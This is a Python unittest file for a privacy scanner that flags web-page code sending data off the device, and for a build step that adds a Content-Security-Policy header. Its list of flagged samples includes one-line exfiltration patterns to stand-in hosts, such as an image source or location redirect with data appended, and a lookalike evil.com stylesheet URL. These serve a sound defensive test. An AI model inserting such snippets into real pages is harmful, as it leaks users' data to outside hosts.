#!/usr/bin/env python3
"""Tests for the browser-only data rule: python3 tools/test_privacy.py"""
import pathlib, tempfile, time, unittest

import build, privacy

BREAKS_THE_RULE = [
    "fetch('/x')", "const f = window.fetch;", "new XMLHttpRequest()", "navigator.sendBeacon('/a')",
    "new WebSocket(u)", "new EventSource(u)", "new RTCPeerConnection()",
    "<form method=post action='/s'>", "<button formaction='/s'>",
    "document.cookie='a=1'", "cookieStore.set('a','b')",
    '<script src="https://cdn.jsdelivr.net/npm/x"></script>', "<script\n async\n src=//x.com/a.js>",
    '<img alt="a" src="https://t.co/p.gif">', "background:url(https://a.com/x.png)",
    '@import "https://a.com/x.css"', "i.src='https://a.com/?'+d", 'import x from "https://esm.sh/x"',
    '<link rel=stylesheet href="https://fonts.googleapis.com.evil.com/x">',
    '<meta http-equiv="refresh" content="0;url=https://a.com">', "location.href = 'https://a.com/?' + d",
    "location.replace(`https://a.com/${d}`)",
    "import('./x.js')", "navigator.serviceWorker.register('s')", "parent.postMessage(d, '*')",
    "window.storage.set('k', v, true)", "window.claude.complete(p)", "self.claude?.db",
]
FINE = [
    "localStorage.setItem('a','b')", "indexedDB.open('x')", '<a href="https://example.com">x</a>',
    '<link href="https://fonts.googleapis.com/css2?family=X" rel="stylesheet">',
    "@font-face{src:url(https://fonts.gstatic.com/s/a.woff2)}", '<img src="data:image/png;base64,AA">',
    '<img src="a.png">', '<form id="p" hidden>', "xmlns='http://www.w3.org/2000/svg'", "self.claude?.hot",
    "Made with claude.ai", "prefetch(x)", "if (location.href == 'https://a.com/') x()", "location.hash = 'a'",
]


class DataRule(unittest.TestCase):
    def test_flags_code_that_breaks_the_rule(self):
        for text in BREAKS_THE_RULE:
            with self.subTest(text):
                self.assertTrue(privacy.scan_text(text))

    def test_leaves_ordinary_pages_alone(self):
        for text in FINE:
            with self.subTest(text):
                self.assertEqual(privacy.scan_text(text), [])

    def test_unclosed_tags_do_not_stall_the_scan(self):
        start = time.monotonic()
        for tag in ("<img ", "<form ", "<meta "):
            privacy.scan_text(tag * 20000)
        # an embedded picture is one huge word; the email check must stay quick and still see past it
        self.assertEqual(len(privacy.scan_text("aB3" * 200000 + " me@example.com")), 1)
        self.assertLess(time.monotonic() - start, 10)

    def test_every_acorn_is_served_with_the_policy(self):
        for name, app in [(a["name"], a["pwa"]) for a in build.acorns()]:
            with self.subTest(name), tempfile.TemporaryDirectory(dir=build.ROOT) as tmp:
                out = pathlib.Path(tmp) / "out"
                build.build_acorn(name, out, build.config())
                lines = (out / "_headers").read_text().splitlines()
                self.assertEqual(lines[:2], ["/*", "  Content-Security-Policy: " + build.ACORN_CSP
                                             + ("; worker-src 'self'" if app else "")])  # an app's offline worker
                self.assertIn("connect-src 'none'", lines[1])


if __name__ == "__main__":
    unittest.main()
